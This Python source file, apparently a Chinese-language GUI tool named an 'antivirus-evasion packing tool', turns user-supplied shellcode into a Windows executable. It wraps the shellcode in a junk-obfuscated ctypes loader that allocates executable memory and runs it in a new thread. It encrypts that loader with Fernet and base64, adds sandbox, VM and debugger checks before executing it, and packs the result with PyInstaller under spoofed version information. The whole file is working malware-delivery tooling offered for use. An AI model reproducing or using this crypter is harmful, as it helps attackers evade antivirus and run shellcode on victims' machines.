import sys
import os
import shutil
import subprocess
import threading
import base64
from cryptography.fernet import Fernet
import platform
import webbrowser

from PySide6.QtWidgets import (
    QApplication, QMainWindow, QWidget, QVBoxLayout, QHBoxLayout, QGridLayout,
    QTabWidget, QFrame, QGroupBox, QLabel, QPushButton, QLineEdit, QTextEdit,
    QCheckBox, QComboBox, QProgressBar, QFileDialog, QMessageBox, QScrollArea,
    QSizePolicy, QStatusBar
)
from PySide6.QtCore import Qt, QThread, Signal, QUrl
from PySide6.QtGui import QFont, QColor, QPalette, QAction, QIcon

SAMPLE_CODE = '''
'''


def generate_encrypted_code(shellcode):
    global SAMPLE_CODE
    SAMPLE_CODE = f'''
def LCYWpIHMJUqsOAuozHZsRgKMQGRVAVmsrXirVCXXSRrxIWarsChpxAoxhKhfBMph():
    import ctypes
    LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ = 'CbhmLDeMefohRNWokyuZCzxqvMxECsVrOojxZiARcpmzjSqymYXJaAqTKHsUxOKJ'
    DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa = 'IjITOhqthddnYHNnzbUAZzbjKiGVYmbydCWIjntqfRXqLZYXqpVnodQPRiscbJQZ'
    rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj = 'bdYZZJmCvzqWRDpnzgwAwpSEKOKsdoPupeDUiYtnJwXfytxxUEDedQYgpakScfnY'
    PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT = 'UIkCnpfDoPOiuPKrqYGMMmHYgFEfYVTFFESEgMifBnIyyQRWBzhlOEHeuzQhSZzg'
    if DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa == LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ:
        for LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ in DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
            if DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa == DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
                rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj = 'PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT'
            elif rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj == PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT:
                PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT = LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ
            else:
                LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ = DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa
    elif rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj == rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj:
        for rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj in DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
            if PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT == DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
                rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj = 'PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT'
            elif rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj == PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT:
                PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT = LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ
            else:
                LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ = DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa
                for rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj in DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
                    if PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT == DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
                        rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj = 'PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT'
                    elif rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj == PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT:
                        PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT = LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ
                    else:
                        LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ = PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT
    else:
        LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ = DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa
        #替换下面的shellcode 为实际的shellcode
    UCjjBnJyOwpJFJutVCrTpxitmbhCzylaZqHcKdULJRZHylXKGAjNMHNeGjMnhXpt = b"{shellcode}"

    ctypes.windll.kernel32.VirtualAlloc.restype = ctypes.c_uint64
    jGtarBwIQqxvbUDjfcPpVAbBMENTqyGSNXjYqbBEVFhREVfJDqvtBVxKPmouzyim = ctypes.windll.kernel32.VirtualAlloc(0, len(UCjjBnJyOwpJFJutVCrTpxitmbhCzylaZqHcKdULJRZHylXKGAjNMHNeGjMnhXpt), 0x3000, 0x40)
    ctypes.windll.kernel32.RtlMoveMemory(ctypes.c_uint64(jGtarBwIQqxvbUDjfcPpVAbBMENTqyGSNXjYqbBEVFhREVfJDqvtBVxKPmouzyim), ctypes.create_string_buffer(UCjjBnJyOwpJFJutVCrTpxitmbhCzylaZqHcKdULJRZHylXKGAjNMHNeGjMnhXpt), len(UCjjBnJyOwpJFJutVCrTpxitmbhCzylaZqHcKdULJRZHylXKGAjNMHNeGjMnhXpt))
    hJbDjwjdnbzeJQXjlgfBFRysdUmTgYFmyYnAptcuwNVYRihSsFKEJyvdRRcuYCfO = ctypes.windll.kernel32.CreateThread(0, 0, ctypes.c_uint64(jGtarBwIQqxvbUDjfcPpVAbBMENTqyGSNXjYqbBEVFhREVfJDqvtBVxKPmouzyim), 0, 0, 0)
    ctypes.windll.kernel32.WaitForSingleObject(hJbDjwjdnbzeJQXjlgfBFRysdUmTgYFmyYnAptcuwNVYRihSsFKEJyvdRRcuYCfO, -1)
LCYWpIHMJUqsOAuozHZsRgKMQGRVAVmsrXirVCXXSRrxIWarsChpxAoxhKhfBMph()
'''
    print(SAMPLE_CODE)
    key = Fernet.generate_key()
    res1 = "key = b'" + key.decode() + "'"
    f = Fernet(key)
    b64shell = (base64.b64encode(SAMPLE_CODE.encode()))
    encrypted_code = f.encrypt(b64shell)
    res2 = "encrypted_code = b'" + encrypted_code.decode() + "'"
    return res1, res2


class PackagingThread(QThread):
    log_signal = Signal(str)
    finished_signal = Signal(bool, str)
    progress_signal = Signal()

    def __init__(self, params):
        super().__init__()
        self.params = params

    def run(self):
        try:
            self.progress_signal.emit()
            self.log_signal.emit("=== 开始打包过程 ===")

            # 获取参数
            user_code = self.params['user_code']
            icon_file = self.params['icon_file']
            output_dir = self.params['output_dir']
            app_name = self.params['app_name']
            version = self.params['version']
            company = self.params['company']
            one_file = self.params['one_file']
            console = self.params['console']
            upx = self.params['upx']
            clean_build = self.params['clean_build']
            noconfirm = self.params['noconfirm']
            upx_dir = self.params['upx_dir']
            hidden_imports = self.params['hidden_imports']

            if not app_name:
                app_name = "MyApp"
                self.log_signal.emit("警告: 使用默认应用程序名称 'MyApp'")

            if not version:
                version = "1.0.0"
                self.log_signal.emit("警告: 使用默认版本号 '1.0.0'")

            # 创建工作目录
            work_dir = os.path.join(os.getcwd(), "temp_build")
            if os.path.exists(work_dir):
                shutil.rmtree(work_dir)
            os.makedirs(work_dir)

            self.log_signal.emit(f"创建临时工作目录: {work_dir}")

            # 加密代码
            user_code = user_code.replace('"', '')
            user_key, user_encrypted_code = generate_encrypted_code(user_code)

            # 准备模板代码
            template_code = '''import base64
import ctypes
import platform
import time
import psutil
import os
import sys
from cryptography.fernet import Fernet

def is_sandboxed():
    if psutil.disk_usage("/").total < (60 * 1024 ** 3):
        return True

    if psutil.virtual_memory().total < (2 * 1024 ** 3):
        return True

    if psutil.cpu_count(logical=False) < 2:
        return True


    manufacturer = platform.uname().machine.lower()
    if any(keyword in manufacturer for keyword in ["vmware", "virtualbox", "kvm", "qemu"]):
        return True

    suspicious_names = ["sandbox", "malware", "test", "admin"]
    if any(name in os.getlogin().lower() for name in suspicious_names):
        return True
    if any(name in platform.node().lower() for name in suspicious_names):
        return True

    if "Sandboxie" in os.getenv("USERDOMAIN", "") or "Sandbox" in os.getenv("USERNAME", ""):
        return True

    if sys.platform == "win32":
        kernel32 = ctypes.windll.kernel32
        if kernel32.IsDebuggerPresent():
            return True

    return False


class SafeLoader:
    def __init__(self, encrypted_code, key):
        self.encrypted_code = encrypted_code
        self.key = key

    def load_and_execute(self):
        if is_sandboxed():
            print("Sandbox detected. Exiting...")
            return

        try:
            f = Fernet(self.key)
            decrypted_code = base64.b64decode(f.decrypt(self.encrypted_code)).decode()
            exec(decrypted_code)
        except Exception as e:
            print(f"Error: {e}")


if __name__ == "__main__":
    start_time = time.time()
    print("hello")
    {key}
    {encrypted_code}
    loader = SafeLoader(encrypted_code, key)
    loader.load_and_execute()
'''
            final_code = template_code.replace("{key}", user_key)
            final_code = final_code.replace("{encrypted_code}", user_encrypted_code)

            # 写入主程序文件
            main_py_path = os.path.join(work_dir, f"{app_name}.py")
            with open(main_py_path, 'w', encoding='utf-8') as f:
                f.write(final_code)

            self.log_signal.emit(f"创建主程序文件: {main_py_path}")

            # 构建PyInstaller命令
            cmd = [sys.executable, "-m", "PyInstaller"]

            # 添加基本选项
            if one_file:
                cmd.append("--onefile")
            else:
                cmd.append("--onedir")

            if not console:
                cmd.append("--windowed")

            if clean_build:
                cmd.append("--clean")

            if noconfirm:
                cmd.append("--noconfirm")

            # 添加隐藏导入
            for imp in hidden_imports.split(','):
                cmd.extend(["--hidden-import", imp.strip()])

            # 添加图标
            if icon_file and os.path.exists(icon_file):
                cmd.extend(["--icon", icon_file])

            # 添加UPX选项
            if upx and upx_dir:
                cmd.extend(["--upx-dir", upx_dir])

            # 添加版本信息
            if version:
                version_file = self.create_version_file(work_dir, app_name, version, company)
                cmd.extend(["--version-file", version_file])

            # 添加路径和名称选项
            cmd.extend(["--name", app_name])
            cmd.extend(["--distpath", output_dir])
            cmd.extend(["--workpath", os.path.join(work_dir, "build")])
            cmd.extend(["--specpath", work_dir])

            # 添加主程序文件
            cmd.append(main_py_path)

            self.log_signal.emit("执行PyInstaller命令:")
            self.log_signal.emit(" ".join(cmd))

            # 执行打包命令
            process = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
                cwd=work_dir,
                encoding='utf-8',
                errors='replace'
            )

            stdout, stderr = process.communicate()

            if stdout:
                for line in stdout.splitlines():
                    self.log_signal.emit(line)

            if stderr:
                self.log_signal.emit("错误信息:")
                for line in stderr.splitlines():
                    self.log_signal.emit(line)

            return_code = process.returncode

            if return_code == 0:
                success_msg = f"打包成功完成!\n输出文件位置: {os.path.join(output_dir, app_name + '.exe')}"
                self.log_signal.emit(success_msg)
                self.finished_signal.emit(True, success_msg)
            else:
                error_msg = f"打包失败! 返回码: {return_code}"
                self.log_signal.emit(error_msg)
                self.finished_signal.emit(False, error_msg)

        except Exception as e:
            error_msg = f"发生错误: {str(e)}"
            self.log_signal.emit(error_msg)
            import traceback
            traceback.print_exc()
            self.finished_signal.emit(False, error_msg)

        finally:
            self.log_signal.emit("=== 打包过程结束 ===")

    def create_version_file(self, work_dir, app_name, version, company):
        """创建版本信息文件"""
        version_info = f"""# UTF-8
#
# For more details about fixed file info 'ffi' see:
# http://msdn.microsoft.com/en-us/library/ms646997.aspx
VSVersionInfo(
  ffi=FixedFileInfo(
    # filevers and prodvers should be always a tuple with four items: (1, 2, 3, 4)
    # Set not needed items to zero 0.
    filevers=({version.split('.')[0]}, {version.split('.')[1]}, {version.split('.')[2]}, 0),
    prodvers=({version.split('.')[0]}, {version.split('.')[1]}, {version.split('.')[2]}, 0),
    # Contains a bitmask that specifies the valid bits 'flags'r
    mask=0x3f,
    # Contains a bitmask that specifies the Boolean attributes of the file.
    flags=0x0,
    # The operating system for which this file was designed.
    # 0x4 - NT and there is no need to change it.
    OS=0x4,
    # The general type of file.
    # 0x1 - the file is an application.
    fileType=0x1,
    # The function of the file.
    # 0x0 - the function is not defined for this fileType
    subtype=0x0,
    # Creation date and time stamp.
    date=(0, 0)
    ),
  kids=[
    StringFileInfo(
      [
      StringTable(
        '040904B0',
        [StringStruct('CompanyName', '{company}'),
        StringStruct('FileDescription', '{app_name}'),
        StringStruct('FileVersion', '{version}'),
        StringStruct('InternalName', '{app_name}'),
        StringStruct('LegalCopyright', 'Copyright ? {company}'),
        StringStruct('OriginalFilename', '{app_name}.exe'),
        StringStruct('ProductName', '{app_name}'),
        StringStruct('ProductVersion', '{version}')])
      ]), 
    VarFileInfo([VarStruct('Translation', [1033, 1200])])
  ]
)
"""
        version_file = os.path.join(work_dir, "version_info.txt")
        with open(version_file, 'w', encoding='utf-8') as f:
            f.write(version_info)

        self.log_signal.emit(f"创建版本信息文件: {version_file}")
        return version_file


class MainWindow(QMainWindow):
    def __init__(self):
        super().__init__()
        self.init_ui()
        self.packaging_thread = None

    def init_ui(self):
        self.setWindowTitle("PP免杀打包工具")
        self.setGeometry(100, 100, 1000, 700)
        self.setMinimumSize(900, 600)

        # 设置字体
        font = QFont("Microsoft YaHei", 10)
        self.setFont(font)

        self.create_menu()
        self.create_central_widget()
        self.create_status_bar()

        # 设置样式表
        self.setStyleSheet("""
            QMainWindow {
                background-color: #f0f0f0;
            }
            QTabWidget::pane {
                border: 1px solid #ccc;
                background: white;
            }
            QTabBar::tab {
                background: #e0e0e0;
                border: 1px solid #ccc;
                padding: 8px 12px;
                margin-right: 2px;
            }
            QTabBar::tab:selected {
                background: white;
                border-bottom: none;
            }
            QGroupBox {
                font-weight: bold;
                border: 1px solid #ccc;
                border-radius: 5px;
                margin-top: 1ex;
                padding-top: 10px;
            }
            QGroupBox::title {
                subcontrol-origin: margin;
                left: 10px;
                padding: 0 5px 0 5px;
            }
            QPushButton {
                background-color: #4CAF50;
                color: white;
                border: none;
                padding: 8px 16px;
                border-radius: 4px;
                font-weight: bold;
            }
            QPushButton:hover {
                background-color: #45a049;
            }
            QPushButton:pressed {
                background-color: #3d8b40;
            }
            QPushButton:disabled {
                background-color: #cccccc;
            }
            QLineEdit, QTextEdit, QComboBox {
                padding: 5px;
                border: 1px solid #ccc;
                border-radius: 4px;
            }
            QCheckBox {
                spacing: 5px;
            }
            QCheckBox::indicator {
                width: 18px;
                height: 18px;
            }
            QProgressBar {
                border: 1px solid #ccc;
                border-radius: 5px;
                text-align: center;
            }
            QProgressBar::chunk {
                background-color: #4CAF50;
            }
        """)

    def create_menu(self):
        menubar = self.menuBar()

        # 文件菜单
        file_menu = menubar.addMenu('文件')

        exit_action = QAction('退出', self)
        exit_action.setShortcut('Ctrl+Q')
        exit_action.triggered.connect(self.close)
        file_menu.addAction(exit_action)

        # 帮助菜单
        help_menu = menubar.addMenu('帮助')

        github_action = QAction('GitHub', self)
        github_action.triggered.connect(lambda: webbrowser.open("https://github.com"))
        help_menu.addAction(github_action)

    def create_central_widget(self):
        central_widget = QWidget()
        self.setCentralWidget(central_widget)

        main_layout = QVBoxLayout(central_widget)
        main_layout.setContentsMargins(10, 10, 10, 10)
        main_layout.setSpacing(10)

        # 标题
        title_layout = QHBoxLayout()
        title_label = QLabel("PP免杀打包工具")
        title_label.setStyleSheet("font-size: 18px; font-weight: bold; color: #2c3e50;")
        title_layout.addWidget(title_label)

        github_link = QPushButton("GitHub")
        github_link.setStyleSheet("background-color: #3498db; color: white;")
        github_link.clicked.connect(lambda: webbrowser.open("https://github.com"))
        title_layout.addWidget(github_link)
        title_layout.addStretch()

        main_layout.addLayout(title_layout)

        # 标签页
        tab_widget = QTabWidget()
        tab_widget.addTab(self.create_code_tab(), "Shellcode编辑")
        tab_widget.addTab(self.create_config_tab(), "配置选项")
        main_layout.addWidget(tab_widget)

        # 按钮和进度条
        button_layout = QHBoxLayout()
        self.pack_button = QPushButton("开始打包")
        self.pack_button.clicked.connect(self.start_packaging)
        button_layout.addWidget(self.pack_button)

        self.progress_bar = QProgressBar()
        self.progress_bar.setRange(0, 0)  # Indeterminate progress
        self.progress_bar.setVisible(False)
        button_layout.addWidget(self.progress_bar)

        main_layout.addLayout(button_layout)

        # 日志区域
        log_group = QGroupBox("打包日志")
        log_layout = QVBoxLayout(log_group)

        self.log_text = QTextEdit()
        self.log_text.setReadOnly(True)
        self.log_text.setMaximumHeight(150)
        self.log_message("就绪: 请输入代码并配置打包选项")
        log_layout.addWidget(self.log_text)

        main_layout.addWidget(log_group)

    def create_code_tab(self):
        widget = QWidget()
        layout = QVBoxLayout(widget)

        # 代码编辑器
        code_group = QGroupBox("Shellcode 编辑器")
        code_layout = QVBoxLayout(code_group)

        self.code_text = QTextEdit()
        self.code_text.setPlainText("请在此输入您的shellcode...")
        self.code_text.setFont(QFont("Consolas", 11))
        code_layout.addWidget(self.code_text)

        layout.addWidget(code_group)

        return widget

    def create_config_tab(self):
        widget = QWidget()
        layout = QHBoxLayout(widget)

        # 左侧配置
        left_widget = QWidget()
        left_layout = QVBoxLayout(left_widget)

        # 应用程序信息
        app_info_group = QGroupBox("应用程序信息")
        app_info_layout = QGridLayout(app_info_group)

        app_info_layout.addWidget(QLabel("应用程序名称:"), 0, 0)
        self.app_name_edit = QLineEdit("MyApp")
        app_info_layout.addWidget(self.app_name_edit, 0, 1)

        app_info_layout.addWidget(QLabel("版本号:"), 1, 0)
        self.app_version_edit = QLineEdit("1.0.0")
        app_info_layout.addWidget(self.app_version_edit, 1, 1)

        app_info_layout.addWidget(QLabel("公司名称:"), 2, 0)
        self.company_name_edit = QLineEdit()
        app_info_layout.addWidget(self.company_name_edit, 2, 1)

        left_layout.addWidget(app_info_group)

        # 文件路径
        path_group = QGroupBox("文件路径")
        path_layout = QGridLayout(path_group)

        path_layout.addWidget(QLabel("图标文件:"), 0, 0)
        self.icon_path_edit = QLineEdit()
        path_layout.addWidget(self.icon_path_edit, 0, 1)
        icon_browse_btn = QPushButton("浏览...")
        icon_browse_btn.clicked.connect(self.browse_icon)
        path_layout.addWidget(icon_browse_btn, 0, 2)

        path_layout.addWidget(QLabel("输出目录:"), 1, 0)
        self.output_path_edit = QLineEdit(os.path.join(os.getcwd(), "dist"))
        path_layout.addWidget(self.output_path_edit, 1, 1)
        output_browse_btn = QPushButton("浏览...")
        output_browse_btn.clicked.connect(self.browse_output)
        path_layout.addWidget(output_browse_btn, 1, 2)

        left_layout.addWidget(path_group)
        left_layout.addStretch()

        # 右侧配置
        right_widget = QWidget()
        right_layout = QVBoxLayout(right_widget)

        # 打包选项
        options_group = QGroupBox("打包选项")
        options_layout = QVBoxLayout(options_group)

        self.one_file_cb = QCheckBox("单文件打包 (--onefile)")
        self.one_file_cb.setChecked(True)
        options_layout.addWidget(self.one_file_cb)

        self.console_cb = QCheckBox("显示控制台窗口 (--console)")
        self.console_cb.setChecked(False)
        options_layout.addWidget(self.console_cb)

        self.upx_cb = QCheckBox("使用UPX压缩 (--upx-dir)")
        self.upx_cb.setChecked(False)
        options_layout.addWidget(self.upx_cb)

        self.clean_build_cb = QCheckBox("清理构建文件 (--clean)")
        self.clean_build_cb.setChecked(True)
        options_layout.addWidget(self.clean_build_cb)

        self.noconfirm_cb = QCheckBox("不确认覆盖 (--noconfirm)")
        self.noconfirm_cb.setChecked(True)
        options_layout.addWidget(self.noconfirm_cb)

        right_layout.addWidget(options_group)

        # 高级选项
        adv_group = QGroupBox("高级选项")
        adv_layout = QGridLayout(adv_group)

        adv_layout.addWidget(QLabel("UPX目录:"), 0, 0)
        self.upx_dir_edit = QLineEdit()
        adv_layout.addWidget(self.upx_dir_edit, 0, 1)
        upx_browse_btn = QPushButton("浏览...")
        upx_browse_btn.clicked.connect(self.browse_upx_dir)
        adv_layout.addWidget(upx_browse_btn, 0, 2)

        adv_layout.addWidget(QLabel("隐藏导入:"), 1, 0)
        self.hidden_imports_edit = QLineEdit("ctypes")
        adv_layout.addWidget(self.hidden_imports_edit, 1, 1, 1, 2)

        right_layout.addWidget(adv_group)
        right_layout.addStretch()

        layout.addWidget(left_widget)
        layout.addWidget(right_widget)
        layout.setStretch(0, 1)
        layout.setStretch(1, 1)

        return widget

    def create_status_bar(self):
        self.status_bar = QStatusBar()
        self.setStatusBar(self.status_bar)
        self.status_label = QLabel("就绪")
        self.status_bar.addWidget(self.status_label)

    def browse_icon(self):
        file_path, _ = QFileDialog.getOpenFileName(
            self, "选择图标文件", "", "图标文件 (*.ico);;所有文件 (*)"
        )
        if file_path:
            self.icon_path_edit.setText(file_path)

    def browse_output(self):
        dir_path = QFileDialog.getExistingDirectory(self, "选择输出目录")
        if dir_path:
            self.output_path_edit.setText(dir_path)

    def browse_upx_dir(self):
        dir_path = QFileDialog.getExistingDirectory(self, "选择UPX目录")
        if dir_path:
            self.upx_dir_edit.setText(dir_path)

    def log_message(self, message):
        self.log_text.append(message)
        self.log_text.verticalScrollBar().setValue(
            self.log_text.verticalScrollBar().maximum()
        )

    def start_packaging(self):
        # 收集参数
        params = {
            'user_code': self.code_text.toPlainText().strip(),
            'icon_file': self.icon_path_edit.text(),
            'output_dir': self.output_path_edit.text(),
            'app_name': self.app_name_edit.text().strip(),
            'version': self.app_version_edit.text().strip(),
            'company': self.company_name_edit.text().strip(),
            'one_file': self.one_file_cb.isChecked(),
            'console': self.console_cb.isChecked(),
            'upx': self.upx_cb.isChecked(),
            'clean_build': self.clean_build_cb.isChecked(),
            'noconfirm': self.noconfirm_cb.isChecked(),
            'upx_dir': self.upx_dir_edit.text(),
            'hidden_imports': self.hidden_imports_edit.text()
        }

        # 启动打包线程
        self.packaging_thread = PackagingThread(params)
        self.packaging_thread.log_signal.connect(self.log_message)
        self.packaging_thread.finished_signal.connect(self.on_packaging_finished)
        self.packaging_thread.progress_signal.connect(self.on_packaging_started)
        self.packaging_thread.start()

    def on_packaging_started(self):
        self.pack_button.setEnabled(False)
        self.progress_bar.setVisible(True)
        self.status_label.setText("正在打包...")

    def on_packaging_finished(self, success, message):
        self.pack_button.setEnabled(True)
        self.progress_bar.setVisible(False)
        self.status_label.setText("打包完成" if success else "打包失败")

        if success:
            QMessageBox.information(self, "成功", message)
        else:
            QMessageBox.critical(self, "错误", message)


def main():
    app = QApplication(sys.argv)

    # 设置应用程序属性
    app.setApplicationName("PP免杀打包工具")
    app.setApplicationVersion("1.0")

    window = MainWindow()
    window.show()

    sys.exit(app.exec())


if __name__ == "__main__":
    main()
